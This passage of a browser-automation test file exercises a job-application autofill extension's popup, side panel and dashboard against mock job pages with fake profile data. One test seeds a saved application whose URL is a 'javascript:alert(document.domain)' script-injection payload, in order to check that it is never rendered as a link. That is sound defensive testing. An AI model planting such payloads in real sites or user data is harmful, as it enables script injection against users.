/**
 * The extension's own screens as a person uses them: the popup, the side panel, the dashboard. Popup and side
 * panel are the real ones, opened over the page. The rule for all of them: whatever happens elsewhere at the same
 * moment (an application is logged, a page learns an answer, another screen saves), nothing anyone typed is lost.
 *
 *   node --test specs/screens.test.mjs
 */
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { poll, sleep } from '../harness/browser.mjs';
import { lanes } from '../harness/lanes.mjs';
import { formOf, person } from '../harness/lists.mjs';
import { libPage } from '../harness/pages.mjs';
import { PROFILE, RESUME } from '../harness/profile.mjs';

const TESTS = [];
const it = (name, fn) => TESTS.push({ name, fn });

// ── Reading and using a screen ──

const text = (page, sel) => page.$eval(sel, (e) => (e.checkVisibility() ? (e.innerText ?? e.textContent).replace(/\s+/g, ' ').trim() : '')).catch(() => null);
/** Wait until `sel` says `want`; the message shows what it said instead. */
async function says(page, sel, want, why = '') {
  await poll(async () => want.test(await text(page, sel)), 4000);
  assert.match(String(await text(page, sel)), want, `${sel} ${why}`);
}
const value = (page, sel) => page.$eval(sel, (e) => (e.type === 'checkbox' ? e.checked : e.value));
const eventually = async (read, want, why) => { await poll(async () => { try { assert.deepEqual(await read(), want); return true; } catch { return false; } }, 4000); assert.deepEqual(await read(), want, why); };
/** Click it, wherever it is on the page. */
const click = (page, sel, words) => page.evaluate((s, w) => {
  const el = [...document.querySelectorAll(s)].find((e) => !w || e.textContent.includes(w));
  if (!el) throw new Error(`nothing to click: ${s} ${w ?? ''}`);
  el.scrollIntoView({ block: 'center' }); el.click();
}, sel, words);
const set = async (page, sel, words) => { await page.focus(sel); await page.$eval(sel, (e) => e.select?.()); await page.keyboard.type(words); };
const clean = (page) => assert.deepEqual(page.errors, []);

const stored = async (chrome, key) => (await chrome.storage(`hasanify.${key}`))[`hasanify.${key}`];
const profileOf = async (chrome) => (await chrome.send({ type: 'hasanify:getProfile' })).profile;
const dashboard = async (chrome, hash = '', options) => {
  await chrome.send({ type: 'hasanify:getProfile' }); // opens the tab that sends messages: opened later, it would take the keyboard away from the dashboard
  const page = await chrome.screen(`options/options.html${hash}`, options);
  page.on('dialog', (d) => d.accept().catch(() => {}));
  await poll(() => page.evaluate(() => document.body.dataset.ready === ''));
  return page;
};

// ── Pages to apply on ──

const JOB = 'https://careers.northpeak.example/jobs/4001';
const FORM = (more = '') => `<form><label for="f">First name</label><input id="f" name="f"><label for="l">Last name</label><input id="l" name="l"><label for="e">Email</label><input id="e" name="e" type="email">${more}</form>`;
const COLOUR = '<label for="q">What is your favourite colour? *</label><input id="q" name="q" required>';
/** An employer's page around the application form of a job board. */
const EMBEDDED = {
  [JOB]: '<!doctype html><title>Data Analyst - Northpeak</title><h1>Data Analyst</h1><p>What you will do …</p><iframe src="https://boards.greenhouse.io/embed/job_app?for=northpeak&token=4001" width="800" height="600"></iframe>',
  'https://boards.greenhouse.io/embed/job_app': `<!doctype html><title>Job Application for Data Analyst at Northpeak</title><h1>Data Analyst</h1>${FORM(COLOUR)}`,
};
const plain = (title, body) => `<!doctype html><title>${title} - Acme Outdoor</title><h1>${title}</h1>${body}`;

// ── The popup ──

it('popup: a form in a frame of the employer’s page: the board is named, one press fills it, the numbers are still there later', async (chrome) => {
  const tab = await chrome.open({ url: JOB, routes: EMBEDDED });
  let popup = await chrome.popup(tab);
  await says(popup, '#statusText', /^Greenhouse/);
  await says(popup, '#heroSub', /Data Analyst.*Northpeak/);
  await popup.click('#fill');
  await says(popup, '#filled', /^3$/);
  await says(popup, '#todo', /^1$/);
  await says(popup, '#fillText', /again/i);
  assert.equal((await tab.answers()).f, 'Jordan');
  clean(popup);
  await popup.close();
  popup = await chrome.popup(tab);
  await says(popup, '#filled', /^3$/, 'when it is opened again');
  clean(popup);
  await popup.close();
  await tab.close();
});

it('popup: where nothing can run the button is off, and it says why', async (chrome) => {
  await chrome.reset();
  const page = await chrome.browser.newPage();
  await page.goto('chrome://version');
  await page.bringToFront();
  const popup = await chrome.popup();
  await says(popup, '#heroSub', /can.t run on this page/);
  assert.equal(await popup.$eval('#fill', (b) => b.disabled), true);
  await popup.click('#diagLink');
  await says(popup, '#diagLink', /^(?!.*manifest).*can.t be read/i);
  clean(popup);
  await popup.close();
  await page.close();
});

it('popup: a page without a form, and a form with nothing the profile knows', async (chrome) => {
  const page = await chrome.open({ url: 'https://news.example.com/today', html: '<!doctype html><title>News</title><h1>Today</h1><p>Rain.</p>' });
  let popup = await chrome.popup(page);
  await popup.click('#fill');
  await says(popup, '#heroSub', /no application form/i);
  await popup.close();
  await page.close();
  const tab = await chrome.open({ url: 'https://jobs.example.com/9', html: plain('Painter', `<form>${COLOUR}<label for="w">Which is your best painting? *</label><input id="w" name="w" required></form>`) });
  popup = await chrome.popup(tab);
  await popup.click('#fill');
  await says(popup, '#todo', /^2$/);
  await says(popup, '#heroSub', /nothing .*(profile|answer)/i);
  clean(popup);
  await popup.close();
  await tab.close();
});

it('popup and side panel: everything was filled by hand already: they say that nothing was left, not that nothing was found', async (chrome) => {
  const url = `${CAREERS}/7/apply`, tab = await chrome.open({ url, html: job('Senior Data Analyst') });
  for (const [id, words] of [['#f', 'Jo'], ['#l', 'Testwell'], ['#e', 'jo@example.com']]) { await tab.page.click(id); await tab.page.keyboard.type(words); }
  const popup = await chrome.popup(tab);
  await popup.click('#fill');
  await says(popup, '#heroSub', /nothing left to fill/i);
  assert.equal(await text(popup, '#results'), '', 'no "0 fields filled"');
  clean(popup);
  await popup.close();
  const panel = await chrome.sidePanel(tab);
  await panel.click('#fillBtn');
  await says(panel, '#fillNote', /nothing left to fill/i);
  assert.equal((await tab.answers()).f, 'Jo');
  clean(panel);
  await panel.close(); await tab.close();
});

it('popup and side panel: Autofill is pressed while the page is being filled already: they tell how that ended', async (chrome) => {
  const url = 'https://boards.greenhouse.io/acme/jobs/7001';
  // A list that takes its time: the run by itself goes on for a while after the first boxes are filled.
  const slow = `<label id="cl" for="c">Country *</label><button type="button" id="c" role="combobox" aria-haspopup="listbox" aria-expanded="false" aria-controls="cs" aria-labelledby="cl c">Select…</button><ul id="cs" role="listbox" hidden><li role="option">Canada</li><li role="option">United States</li></ul>
    <script>c.onclick = () => { setTimeout(() => { cs.hidden = false; c.ariaExpanded = 'true'; }, 900); }; cs.onclick = (e) => { c.textContent = e.target.textContent; cs.hidden = true; c.ariaExpanded = 'false'; };</script>`;
  const html = job('Senior Data Analyst').replace('</form>', `${slow}</form>`), start = 'https://careers.acme.example/', first = (tab) => tab.page.$eval('#f', (e) => e.value).catch(() => ''), ofCountry = (tab) => tab.page.$eval('#c', (e) => e.textContent);
  let tab = await chrome.open({ url: start, routes: { [start]: plain('Team stories', ''), [url]: html }, settings: { autoFillOnKnownATS: true } });
  const panel = await chrome.sidePanel(tab);
  await tab.page.goto(url);
  assert.ok(await poll(async () => await first(tab) === 'Jordan', 8000, 20));
  assert.equal(await ofCountry(tab), 'Select…', 'it is still being filled');
  await press(panel, '#fillBtn');
  await says(panel, '#fillNote', /[.!]$/);
  assert.equal(await text(panel, '#fillNote'), 'Filled 4 fields. Look it over before you submit.');
  assert.equal(await ofCountry(tab), 'United States');
  clean(panel);
  await panel.close(); await tab.close();
});

it('popup and side panel: the site loads its page again in the middle: they say that filling goes on there', async (chrome) => {
  // Like Taleo: a change goes to the server, and the whole page comes back.
  const again = `<script>const is = JSON.parse(sessionStorage.is ?? '{}'); for (const i of document.querySelectorAll('input')) { i.value = is[i.id] ?? ''; i.onchange = () => { const first = i.id === 'e' && !is.sent; Object.assign(is, { [i.id]: i.value, sent: is.sent || first }); sessionStorage.is = JSON.stringify(is); if (first) location.reload(); }; }</script>`;
  for (const [open, button, line] of [['popup', '#fill', '#heroSub'], ['sidePanel', '#fillBtn', '#fillNote']]) {
    const tab = await chrome.open({ url: `${CAREERS}/7/apply`, html: job('Senior Data Analyst', 'Acme Outdoor', again) }), screen = await chrome[open](tab);
    await poll(() => screen.$eval(button, (b) => !b.disabled));
    await screen.click(button);
    await says(screen, line, /loaded again.*goes on/i);
    await eventually(() => tab.answers().catch(() => null), { f: 'Jordan', l: 'Testwell', e: PROFILE.personal.email });
    await sleep(300);
    assert.match(await text(screen, line), /loaded again.*goes on/i, 'and it stays');
    clean(screen);
    await screen.close(); await tab.close();
  }
});

it('popup: with an empty profile it leads to the dashboard first', async (chrome) => {
  const tab = await chrome.open({ url: JOB, routes: EMBEDDED });
  await chrome.background(() => chrome.storage.local.remove('hasanify.profile'));
  const popup = await chrome.popup(tab);
  await says(popup, '#fillText', /set up your profile/i);
  const coming = chrome.browser.waitForTarget((t) => t.url().includes('options/options.html'), { timeout: 5000 });
  await popup.click('#fill');
  await (await (await coming).asPage()).close();
  await tab.close();
});

it('popup and side panel: a switch changes only itself, and the other screen shows it', async (chrome) => {
  const tab = await chrome.open({ url: JOB, routes: EMBEDDED, settings: { followUpDays: 21 } });
  const panel = await chrome.sidePanel(tab);
  await panel.evaluate(() => { document.getElementById('accSettings').open = true; });
  const popup = await chrome.screen('popup/popup.html'); // Chrome opens no popup while the side panel has the focus
  await poll(() => popup.$eval('#ring', (r) => r.dataset.v !== '0%'));
  await Promise.all([click(popup, '[data-setting="showWidget"]'), panel.evaluate(() => { const g = document.querySelector('[data-setting="dailyGoal"]'); g.value = '25'; g.dispatchEvent(new Event('change', { bubbles: true })); })]);
  await eventually(async () => { const s = await stored(chrome, 'settings'); return [s.showWidget, s.dailyGoal, s.followUpDays]; }, [false, 25, 21]);
  await eventually(() => value(panel, '[data-setting="showWidget"]'), false, 'the side panel still shows the old switch');
  await says(panel, '#goalText', /25/);
  clean(popup); clean(panel);
  await popup.close(); await panel.close(); await tab.close();
});

it('popup: "Copy diagnostics" copies how the form is built, in every frame, and nothing of what is in it', async (chrome) => {
  const tab = await chrome.open({ url: JOB, routes: EMBEDDED });
  await tab.fill();
  const popup = await chrome.popup(tab);
  await popup.evaluate(() => { window.copied = []; navigator.clipboard.writeText = async (t) => { window.copied.push(t); }; });
  await popup.click('#diagLink');
  await says(popup, '#diagLink', /copied/i);
  const [copied] = await popup.evaluate(() => window.copied);
  assert.match(copied, /favourite colour/);
  assert.doesNotMatch(copied, /Testwell|jordan\.testwell/);
  clean(popup);
  await popup.close();
  await tab.close();
});

it('popup and side panel: everything is reached with Tab, has a name of its own, and shows where the focus is', async (chrome) => {
  const tab = await chrome.open({ url: JOB, routes: EMBEDDED });
  const popup = await chrome.popup(tab), reached = new Set(), ringOf = (page, sel) => page.$eval(sel, (e) => getComputedStyle(e.type === 'checkbox' ? e.nextElementSibling : e).boxShadow !== 'none');
  await poll(() => popup.$eval('#ring', (r) => r.dataset.v !== '0%'));
  for (let i = 0; i < 12; i++) {
    await popup.keyboard.press('Tab');
    const id = await popup.evaluate(() => { const e = document.activeElement; return e.dataset.setting ?? e.id; });
    if (id) { reached.add(id); assert.ok(await popup.evaluate(() => { const e = document.activeElement; return getComputedStyle(e.type === 'checkbox' ? e.nextElementSibling : e).boxShadow !== 'none'; }), `no ring around ${id}`); }
  }
  assert.deepEqual([...reached].sort(), ['autoFillOnKnownATS', 'dashLink', 'diagLink', 'fill', 'profileCard', 'quickCopy', 'settingsBtn', 'showWidget']);
  const names = async (page) => { const all = [], walk = (n) => { if (/^(button|checkbox|switch|link|textbox|searchbox|combobox|spinbutton)$/.test(n.role)) all.push(`${n.role}: ${n.name ?? ''}`); for (const c of n.children ?? []) walk(c); }; walk(await page.accessibility.snapshot()); return all; };
  const said = await names(popup);
  assert.deepEqual(said.filter((n) => /: $/.test(n)), []);
  for (const want of [/^(checkbox|switch): Autofill on job sites/, /^(checkbox|switch): Show on-page assistant/, /^button: Open dashboard/]) assert.ok(said.some((n) => want.test(n)), `${want} in ${said.join(' | ')}`);
  await popup.close();
  const panel = await chrome.sidePanel(tab);
  await panel.evaluate(() => { for (const d of document.querySelectorAll('details')) d.open = true; });
  await poll(async () => (await names(panel)).length > 30);
  const all = await names(panel), copies = all.filter((n) => /copy/i.test(n));
  assert.deepEqual(all.filter((n) => /: $/.test(n)), []);
  assert.ok(copies.length > 8, all.join(' | '));
  assert.equal(new Set(copies).size, copies.length, 'told apart by their names');
  await panel.focus('[data-setting="overwriteExisting"]');
  await panel.keyboard.press('Tab');
  assert.equal(await ringOf(panel, '[data-setting="preSubmitCheck"]'), true, 'the switch with the focus looks like all the others');
  await panel.close(); await tab.close();
});

it('side panel: long words and a small window: nothing sticks out, and there is room to read', async (chrome) => {
  const long = 'Donaudampfschifffahrtselektrizitätenhauptbetriebswerkbauunterbeamtengesellschaftsleiter';
  const entry = { id: 'long', url: `${CAREERS}/9`, title: long, company: long, status: 'applied', savedAt: Date.now(), appliedAt: Date.now(), history: [] };
  const tab = await chrome.open({ url: `${CAREERS}/7/apply`, html: job(long, long).replace('>First name<', `>${long} (first name)<`), profile: { personal: { city: long, headline: `${long}${long}` } }, storage: { 'hasanify.applications': [entry] } });
  const panel = await panelOn(chrome, tab), sticksOut = () => panel.evaluate(() => [...document.querySelectorAll('body *')].filter((e) => e.checkVisibility() && e.getBoundingClientRect().right > innerWidth + 1).map((e) => e.id || e.className || e.localName).slice(0, 5));
  for (const width of [320, 500]) {
    await panel.setViewport({ width, height: 480 });
    await says(panel, '#pageLine', /Donau/);
    await click(tab.page, '#f'); await tab.page.focus('#f');
    assert.deepEqual([await panel.evaluate(() => document.documentElement.scrollWidth <= innerWidth), await sticksOut()], [true, []], `${width} wide`);
  }
  // The search box stays in reach while they scroll, below the tabs and not under them.
  await panel.setViewport({ width: 320, height: 480 });
  await panel.evaluate(() => { document.scrollingElement.scrollTop = document.scrollingElement.scrollHeight / 2; });
  await sleep(100);
  const { tabs, search } = await panel.evaluate(() => ({ tabs: document.querySelector('.tabs').getBoundingClientRect().bottom, search: document.querySelector('.search').getBoundingClientRect().top }));
  assert.ok(search >= tabs - 1, `the search box starts at ${search}, the tabs end at ${tabs}`);
  await click(panel, '#tabChat');
  await poll(() => panel.$eval('#aiSetup', (e) => !e.hidden));
  const chat = await panel.evaluate(() => ({ log: document.getElementById('chatLog').clientHeight, page: document.documentElement.scrollHeight, foot: document.getElementById('chatFoot').getBoundingClientRect().bottom }));
  assert.ok(chat.log >= 110 && chat.page <= 481 && chat.foot <= 481, JSON.stringify(chat));
  await click(panel, '#tabQuick'); // the next panel opens where this one was closed
  await panel.close(); await tab.close();
});

// ── The side panel ──

it('side panel: fills every frame and says what is left', async (chrome) => {
  const tab = await chrome.open({ url: JOB, routes: EMBEDDED });
  const panel = await chrome.sidePanel(tab);
  await says(panel, '#pageLine', /Data Analyst.*Northpeak.*Greenhouse/);
  await panel.click('#fillBtn');
  await says(panel, '#fillNote', /filled 3 fields.*1 .*left/i);
  assert.equal((await tab.answers()).e, PROFILE.personal.email);
  clean(panel);
  await panel.close(); await tab.close();
});

it('side panel: saved for later, then applied: one entry with the names as they were typed', async (chrome) => {
  const tab = await chrome.open({ url: JOB, routes: EMBEDDED });
  const panel = await chrome.sidePanel(tab);
  await panel.evaluate(() => { document.getElementById('accSave').open = true; });
  await eventually(() => value(panel, '#saveTitle'), 'Data Analyst');
  await set(panel, '#saveTitle', 'Data Analyst, Growth');
  await panel.click('#saveLater');
  await says(panel, '#saveNote', /saved/i);
  await says(panel, '#appliedToday', /^0$/);
  await panel.click('#markApplied');
  await says(panel, '#saveNote', /applied/i);
  await says(panel, '#appliedToday', /^1$/);
  const apps = await stored(chrome, 'applications');
  assert.deepEqual(apps.map((a) => [a.title, a.company, a.status, a.url]), [['Data Analyst, Growth', 'Northpeak', 'applied', JOB]]);
  clean(panel);
  await panel.close(); await tab.close();
});

it('side panel and dashboard count the same applications, and a link that is a script is no link', async (chrome) => {
  const now = Date.now(), app = (id, status, more) => ({ id, status, title: `Job ${id}`, company: 'Acme', url: `https://jobs.example.com/${id}`, savedAt: now, ...(status === 'saved' ? {} : { appliedAt: now }), history: [], ...more });
  const apps = [app('1', 'applied'), app('2', 'interview'), app('3', 'rejected'), app('4', 'saved'), app('5', 'applied', { appliedAt: now - 3 * 86400000 }), app('6', 'saved', { url: 'javascript:alert(document.domain)', savedAt: now + 1000 })];
  const tab = await chrome.open({ url: JOB, routes: EMBEDDED, storage: { 'hasanify.applications': apps } });
  const panel = await chrome.sidePanel(tab), dash = await dashboard(chrome, '#applications');
  await says(panel, '#appliedToday', /^3$/);
  await says(dash, '#appTally .tally-cell b', /^3$/);
  for (const page of [panel, dash]) assert.deepEqual(await page.$$eval('a[href]', (all) => all.map((a) => a.href).filter((h) => !/^(https?|chrome-extension):/.test(h))), []);
  clean(panel); clean(dash);
  await dash.close(); await panel.close(); await tab.close();
});

it('side panel: follows the tab in front, the next page in it, and a site that changes its address without loading', async (chrome) => {
  const first = await chrome.open({ url: JOB, routes: { ...EMBEDDED, 'https://careers.northpeak.example/jobs/7': plain('Data Engineer', FORM()) } });
  const second = await chrome.open({ url: 'https://jobs.example.com/12', html: plain('Welder', FORM()), keep: true });
  const panel = await chrome.sidePanel(first);
  await says(panel, '#pageLine', /Data Analyst/);
  await second.page.bringToFront();
  await says(panel, '#pageLine', /Welder/);
  await first.page.bringToFront();
  await says(panel, '#pageLine', /Data Analyst/);
  await first.page.goto('https://careers.northpeak.example/jobs/7');
  await says(panel, '#pageLine', /Data Engineer/);
  await first.page.evaluate(() => { history.pushState({}, '', '/jobs/8'); document.title = 'Data Scientist - Acme Outdoor'; document.querySelector('h1').textContent = 'Data Scientist'; });
  await says(panel, '#pageLine', /Data Scientist/);
  clean(panel);
  await panel.close(); await first.close(); await second.close();
});

it('side panel: a title that was corrected by hand stays while the page goes on loading', async (chrome) => {
  const tab = await chrome.open({ url: JOB, routes: EMBEDDED });
  const panel = await chrome.sidePanel(tab);
  await panel.evaluate(() => { document.getElementById('accSave').open = true; });
  await eventually(() => value(panel, '#saveTitle'), 'Data Analyst');
  await set(panel, '#saveTitle', 'Analyst II');
  await panel.focus('#search');
  await tab.page.evaluate(() => { document.title = '(1) Data Analyst - Northpeak'; });
  await sleep(700);
  assert.equal(await value(panel, '#saveTitle'), 'Analyst II');
  await panel.close(); await tab.close();
});

// ── The side panel: the job it shows and saves is the one on the screen ──

const CAREERS = 'https://careers.acme.example/jobs', HATS = 'https://jobs.contoso.example/openings/99/apply', DAY = 86400000;
const job = (title, company = 'Acme Outdoor', more = '') => `<!doctype html><title>${title} - ${company}</title><main><h1>${title}</h1>${FORM()}</main>${more}`;
const panelOn = async (chrome, tab) => { const panel = await chrome.sidePanel(tab); await panel.evaluate(() => { document.getElementById('accSave').open = true; }); return panel; };
/** What stands in the boxes of "Save application". */
const names = (panel) => panel.evaluate(() => ['saveTitle', 'saveCompany'].map((id) => document.getElementById(id).value));
const isOff = (panel, sel) => panel.$eval(sel, (b) => b.disabled);
const press = (panel, sel) => panel.$eval(sel, (b) => b.click());
const listed = async (chrome) => ((await stored(chrome, 'applications')) ?? []).map((a) => [a.url, a.title, a.company, a.status]);
/** The page has no time for anybody, like a heavy one while it builds itself. */
const busy = (tab, ms) => tab.page.evaluate((n) => { setTimeout(() => { const end = performance.now() + n; while (performance.now() < end); }, 0); }, ms);
const inFront = (chrome, tab) => chrome.background((id) => chrome.tabs.update(id, { active: true }).then(() => 1), tab.tabId);
const never = () => new Promise(() => {});

it('side panel: a board that draws its jobs without loading a page: the one that stands there now is shown and saved', async (chrome) => {
  const tab = await chrome.open({ url: `${CAREERS}/7/apply`, html: job('Senior Data Analyst').replace('Senior Data Analyst -', 'Careers -') }), { page } = tab;
  const panel = await panelOn(chrome, tab), draw = (title, ms) => page.evaluate((t, wait) => { setTimeout(() => { document.querySelector('h1').textContent = t; }, wait); }, title, ms);
  await eventually(() => names(panel), ['Senior Data Analyst', 'Acme Outdoor']);
  await page.evaluate(() => history.pushState({}, '', '/jobs/8/apply'));
  await draw('Warehouse Planner', 700);
  await eventually(() => names(panel), ['Warehouse Planner', 'Acme Outdoor'], 'the address changed first');
  await draw('Shift Lead', 0); // not even the address says so
  await sleep(100);
  await press(panel, '#markApplied');
  await says(panel, '#saveNote', /applied/i);
  assert.deepEqual(await listed(chrome), [[`${CAREERS}/8/apply`, 'Shift Lead', 'Acme Outdoor', 'applied']]);
  clean(panel);
  await panel.close(); await tab.close();
});

it('side panel: another tab comes to the front: names, notes and corrections of the last one stay with that one', async (chrome) => {
  const a = await chrome.open({ url: `${CAREERS}/7/apply`, html: job('Senior Data Analyst') }), b = await chrome.open({ url: HATS, html: job('Pricing Analyst', 'Contoso Hats'), keep: true });
  const panel = await panelOn(chrome, a);
  await eventually(() => names(panel), ['Senior Data Analyst', 'Acme Outdoor']);
  await press(panel, '#fillBtn');
  await says(panel, '#fillNote', /filled 3/i);
  await set(panel, '#saveTitle', 'Senior Data Analyst (Austin)'); // and the cursor stays there
  await inFront(chrome, b);
  await eventually(() => names(panel), ['Pricing Analyst', 'Contoso Hats']);
  assert.equal(await text(panel, '#fillNote'), '');
  await press(panel, '#markApplied');
  await says(panel, '#saveNote', /applied/i);
  await inFront(chrome, a);
  await eventually(() => names(panel), ['Senior Data Analyst (Austin)', 'Acme Outdoor'], 'corrected there before');
  assert.equal(await text(panel, '#saveNote'), '');
  await press(panel, '#markApplied');
  await says(panel, '#saveNote', /applied/i);
  assert.deepEqual(await listed(chrome), [[HATS, 'Pricing Analyst', 'Contoso Hats', 'applied'], [`${CAREERS}/7/apply`, 'Senior Data Analyst (Austin)', 'Acme Outdoor', 'applied']]);
  clean(panel);
  await panel.close(); await a.close(); await b.close();
});

it('side panel: what came of Autofill is said beside its own page and nowhere else, also when that is closed', async (chrome) => {
  const b = await chrome.open({ url: HATS, html: job('Pricing Analyst', 'Contoso Hats') }), a = await chrome.open({ url: `${CAREERS}/7/apply`, html: job('Senior Data Analyst'), keep: true });
  const panel = await panelOn(chrome, a);
  await says(panel, '#pageLine', /Senior Data Analyst/);
  await busy(a, 1500);
  await press(panel, '#fillBtn');
  await says(panel, '#fillNote', /filling/i);
  await inFront(chrome, b);
  await says(panel, '#pageLine', /Pricing Analyst/);
  assert.deepEqual([await text(panel, '#fillNote'), await isOff(panel, '#fillBtn')], ['', false]);
  await poll(async () => (await a.answers()).f === 'Jordan');
  await sleep(300);
  assert.equal(await text(panel, '#fillNote'), '', 'nothing was filled here');
  await inFront(chrome, a);
  await says(panel, '#pageLine', /Senior Data Analyst/);
  await busy(a, 1500);
  await press(panel, '#fillBtn');
  await chrome.background((id) => chrome.tabs.remove(id), a.tabId);
  await says(panel, '#pageLine', /Pricing Analyst/);
  await sleep(500);
  assert.equal(await text(panel, '#fillNote'), '', 'that tab is gone');
  clean(panel);
  await panel.close(); await b.close();
});

it('side panel: a page that is busy: the job before it is gone at once, and a late answer isn’t taken for the page in front', async (chrome) => {
  const a = await chrome.open({ url: `${CAREERS}/7/apply`, html: job('Senior Data Analyst') }), b = await chrome.open({ url: HATS, html: job('Pricing Analyst', 'Contoso Hats'), keep: true });
  const panel = await panelOn(chrome, b), known = ['Pricing Analyst', 'Contoso Hats'];
  await eventually(() => names(panel), known);
  await busy(a, 2500);
  await inFront(chrome, a);
  await eventually(() => names(panel), ['', '']);
  assert.deepEqual([/Pricing/.test(await text(panel, '#pageLine')), await isOff(panel, '#markApplied'), await isOff(panel, '#saveLater')], [false, true, true]);
  await inFront(chrome, b);
  await eventually(() => names(panel), known);
  await a.page.evaluate(() => 1); // it has time again
  await sleep(300);
  assert.deepEqual(await names(panel), known, 'the answer of the other tab came late');
  await inFront(chrome, a);
  await eventually(() => names(panel), ['Senior Data Analyst', 'Acme Outdoor']);
  assert.equal(await isOff(panel, '#markApplied'), false);
  clean(panel);
  await panel.close(); await a.close(); await b.close();
});

it('side panel: beside a page that is busy the details are there at once and every button works', async (chrome) => {
  const tab = await chrome.open({ url: HATS, html: job('Pricing Analyst', 'Contoso Hats') });
  await busy(tab, 8000);
  const panel = await chrome.sidePanel(tab), page = tab.page.evaluate(() => 1).then(() => 'free', () => 'gone'); // answers when the page has time again
  await says(panel, '#groups', /Testwell/);
  await click(panel, '#tabChat');
  assert.equal(await panel.$eval('#viewChat', (e) => e.hidden), false);
  await click(panel, '#tabQuick');
  await click(panel, '#openDashboard');
  await (await (await chrome.browser.waitForTarget((t) => t.url().includes('options/options.html'), { timeout: 3000 })).asPage()).close();
  assert.equal(await Promise.race([page, sleep(50).then(() => 'busy')]), 'busy', 'the page was free again before the end: this says nothing');
  clean(panel);
  await panel.close(); await tab.close();
});

it('popup and side panel: a picture and an advert that never come hold nothing up', async (chrome) => {
  const start = 'https://jobs.contoso.example/', slow = job('Pricing Analyst', 'Contoso Hats', '<img src="/slow.png"><iframe src="https://ads.example/slot"></iframe>');
  const tab = await chrome.open({ url: start, routes: { [start]: plain('Team stories', ''), [HATS]: slow, 'https://jobs.contoso.example/slow.png': never, 'https://ads.example/slot': never } });
  tab.page.goto(HATS).catch(() => {});
  await poll(() => tab.page.$('#f'));
  const popup = await chrome.popup(tab);
  await says(popup, '#heroSub', /Pricing Analyst · Contoso Hats/);
  await popup.close();
  const panel = await panelOn(chrome, tab);
  await says(panel, '#pageLine', /Pricing Analyst · Contoso Hats/);
  await press(panel, '#fillBtn');
  await says(panel, '#fillNote', /filled 3/i);
  await tab.page.goto(start).catch(() => {});
  await says(panel, '#pageLine', /Team stories/);
  tab.page.goto(HATS).catch(() => {});
  await says(panel, '#pageLine', /Pricing Analyst · Contoso Hats/, 'the panel was open already');
  assert.equal(await isOff(panel, '#fillBtn'), false);
  clean(panel);
  await panel.close(); await tab.close();
});

it('popup and side panel: the form comes late in its frame: they don’t say that there is none, and it is filled then', async (chrome) => {
  const start = 'https://jobs.contoso.example/', board = 'https://boards.greenhouse.io/embed/job_app';
  let arrive;
  const coming = new Promise((r) => { arrive = () => r({ type: 'text/html; charset=utf-8', body: EMBEDDED[board] }); });
  const tab = await chrome.open({ url: start, routes: { ...EMBEDDED, [start]: plain('Team stories', ''), [board]: () => coming } });
  tab.page.goto(JOB).catch(() => {});
  await poll(() => tab.page.$('iframe'));
  const loading = async (page, sel) => { await poll(async () => /loading/.test(await text(page, sel)), 8000); assert.match(await text(page, sel), /still loading.*by itself/i); };
  const popup = await chrome.popup(tab);
  await popup.click('#fill');
  await loading(popup, '#heroSub');
  await popup.close();
  const panel = await chrome.sidePanel(tab);
  await press(panel, '#fillBtn');
  await loading(panel, '#fillNote');
  arrive();
  await eventually(async () => (await tab.answers().catch(() => ({}))).f, 'Jordan');
  clean(panel);
  await panel.close(); await tab.close();
});

it('side panel: names that were corrected by hand stay: in the list, and in the next step of the application', async (chrome) => {
  const mine = { id: 'mine', url: `${CAREERS}/4711`, title: 'Senior Data Analyst, Austin (req. 4711)', company: 'Acme Outdoor Holding, Inc.', status: 'saved', savedAt: Date.now() - 5 * DAY, notes: 'Call Ann', history: [] };
  const first = `${CAREERS}/4711/apply`, tab = await chrome.open({ url: first, routes: { [first]: job('Senior Data Analyst'), [`${first}/step2`]: job('Apply'), [HATS]: job('Pricing Analyst', 'Contoso Hats'), [`${HATS}/step2`]: job('Apply', 'Contoso Hats') }, storage: { 'hasanify.applications': [mine] } });
  const panel = await panelOn(chrome, tab);
  await eventually(() => names(panel), [mine.title, mine.company], 'as it is called in the list');
  await press(panel, '#saveLater');
  await says(panel, '#saveNote', /saved/i);
  assert.deepEqual(await stored(chrome, 'applications'), [mine]);
  await set(panel, '#saveCompany', 'Acme Outdoor AG');
  await tab.page.goto(`${first}/step2`);
  await says(panel, '#pageLine', /Acme/);
  assert.deepEqual(await names(panel), [mine.title, 'Acme Outdoor AG']);
  await press(panel, '#markApplied');
  await says(panel, '#saveNote', /applied/i);
  const [{ notes, ...saved }, ...others] = await stored(chrome, 'applications');
  assert.deepEqual([saved.title, saved.company, saved.status, notes, others], [mine.title, 'Acme Outdoor AG', 'applied', 'Call Ann', []]);
  // One that isn't in the list yet; its address doesn't say that the next step belongs to it.
  await tab.page.goto(HATS);
  await eventually(() => names(panel), ['Pricing Analyst', 'Contoso Hats']);
  await set(panel, '#saveTitle', 'Pricing Analyst II');
  await panel.focus('#saveCompany');
  await panel.$eval('#saveCompany', (e) => e.select());
  await panel.keyboard.press('Backspace'); // that isn't the employer
  await tab.page.goto(`${HATS}/step2`);
  await sleep(500);
  await eventually(() => names(panel), ['Pricing Analyst II', '']);
  await press(panel, '#saveLater');
  await says(panel, '#saveNote', /saved/i);
  assert.deepEqual((await listed(chrome)).slice(1), [[`${HATS}/step2`, 'Pricing Analyst II', '', 'saved']]);
  clean(panel);
  await panel.close(); await tab.close();
});

it('side panel: neither button turns an application back that went on already', async (chrome) => {
  const at = Date.now() - 20 * DAY, far = ['interview', 'offer', 'rejected', 'withdrawn', 'applied'];
  const apps = far.map((status, i) => ({ id: status, url: `${CAREERS}/${5001 + i}`, title: `Analyst ${i}`, company: 'Acme Outdoor', ats: 'Lever', status, savedAt: at, appliedAt: at, followUpAt: at + 7 * DAY, followedUpAt: at + 8 * DAY, history: [{ status, at, by: 'you' }] }));
  const tab = await chrome.open({ url: apps[0].url, routes: Object.fromEntries(apps.map((a) => [new URL(a.url).pathname, job(a.title)])), storage: { 'hasanify.applications': apps } });
  const panel = await panelOn(chrome, tab);
  for (const a of apps) {
    if (a !== apps[0]) await tab.page.goto(a.url);
    await eventually(() => names(panel), [a.title, a.company]);
    for (const button of ['#markApplied', '#saveLater']) {
      await press(panel, button);
      await says(panel, '#saveNote', new RegExp(`already.*${a.status}`, 'i'), button);
    }
  }
  assert.deepEqual(await stored(chrome, 'applications'), apps);
  await says(panel, '#appliedToday', /^0$/);
  clean(panel);
  await panel.close(); await tab.close();
});

it('side panel: a follow-up is due on its day and not before; the list begins with what was done last', async (chrome) => {
